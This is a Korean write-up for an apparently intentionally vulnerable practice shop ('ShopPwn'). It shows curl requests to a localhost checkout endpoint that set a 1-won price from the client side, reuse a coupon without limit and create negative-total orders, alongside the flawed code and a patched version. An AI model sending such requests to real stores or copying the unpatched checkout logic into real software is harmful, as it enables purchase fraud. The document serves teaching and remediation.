# Business Logic Flaws — ShopPwn Write-up

## 개요
- **취약점:** Business Logic Vulnerabilities (CWE-840)
- **영향:** 무제한 쿠폰 중복 사용, 가격 조작(음수 결제), 클라이언트 측 가격 위조
- **엔드포인트:** `POST /orders/checkout`

## 재현 방법

### 1. 클라이언트 측 가격 조작
```bash
# total_price를 클라이언트가 직접 전송 → 1원으로 조작
curl -X POST http://localhost:8000/orders/checkout \
  --cookie "access_token=<유효한_토큰>" \
  -d "product_id=1&quantity=1&total_price=1&coupon_code="
# 결과: 원래 10만원짜리 상품을 1원에 구매
```

### 2. 쿠폰 무제한 중복 사용
```bash
# 동일 쿠폰 코드를 반복 사용 (사용 횟수 제한 없음)
for i in $(seq 1 100); do
  curl -X POST http://localhost:8000/orders/checkout \
    --cookie "access_token=<유효한_토큰>" \
    -d "product_id=1&quantity=1&total_price=50000&coupon_code=SAVE10000"
done
# 결과: 매 주문마다 10,000원 할인 적용
```

### 3. 음수 가격 결제 (환불 악용)
```bash
# 쿠폰 할인액이 상품 가격보다 크면 음수 total_price 발생
# 예: 상품 500원, 쿠폰 할인 10,000원 → -9,500원 결제
curl -X POST http://localhost:8000/orders/checkout \
  --cookie "access_token=<유효한_토큰>" \
  -d "product_id=3&quantity=1&total_price=500&coupon_code=SAVE10000"
# 결과: total_price = -9,500 (음수)으로 주문 생성
```

## 취약한 코드

### `app/vulns/business_logic.py`
```python
def apply_coupon_vulnerable(total_price: float, coupon_code: str, db: Session) -> float:
    """
    비즈니스 로직 취약:
    1. 쿠폰 사용 횟수 추적 없음 → 무제한 중복 사용
    2. total_price를 클라이언트에서 받음 → 가격 조작 가능
    3. 할인 후 음수 허용
    """
    if not coupon_code:
        return total_price
    coupon = db.query(Coupon).filter(Coupon.code == coupon_code).first()
    if coupon:
        return total_price - coupon.discount  # 음수 가능
    return total_price
```

### `app/routers/orders.py`
```python
@router.post("/checkout")
async def checkout(
    request: Request,
    product_id: int = Form(...),
    quantity: int = Form(...),
    total_price: float = Form(...),  # 취약: 클라이언트에서 가격 수신
    coupon_code: str = Form(""),
    db: Session = Depends(get_db),
):
    user_id = get_current_user_id(request) or 1
    final_price = apply_coupon_vulnerable(total_price, coupon_code, db)  # 취약: 비즈니스 로직
    order = Order(user_id=user_id, total_price=final_price, status="pending")
    ...
```

## 패치 코드
```python
def apply_coupon_safe(
    product_id: int, quantity: int,
    coupon_code: str, user_id: int, db: Session
) -> float:
    # 1. 서버에서 가격 직접 조회 (클라이언트 가격 신뢰 금지)
    product = db.query(Product).filter(Product.id == product_id).first()
    if not product:
        raise ValueError("상품을 찾을 수 없습니다.")
    total_price = product.price * quantity

    if not coupon_code:
        return total_price

    coupon = db.query(Coupon).filter(Coupon.code == coupon_code).first()
    if not coupon:
        return total_price

    # 2. 쿠폰 사용 횟수 확인 (사용자당 1회 제한)
    already_used = db.query(CouponUsage).filter(
        CouponUsage.coupon_id == coupon.id,
        CouponUsage.user_id == user_id
    ).first()
    if already_used:
        raise ValueError("이미 사용한 쿠폰입니다.")

    # 3. 음수 방지
    final_price = max(0.0, total_price - coupon.discount)

    # 4. 사용 기록 저장
    db.add(CouponUsage(coupon_id=coupon.id, user_id=user_id))
    return final_price
```

## 원인 / 영향 / 대응
- **원인:** 가격을 클라이언트에서 수신, 쿠폰 사용 이력 미추적, 음수 가격 미검증
- **영향:** 임의 가격으로 구매(1원 결제), 쿠폰 무제한 재사용으로 매출 손실, 음수 금액 주문 생성으로 회계/결제 시스템 오류
- **대응:** 서버 측에서 DB 기반 가격 계산, 쿠폰 사용 이력 테이블로 중복 사용 방지, `max(0, 할인후_가격)` 으로 음수 차단, 주문 금액 이상치 탐지 알람 설정
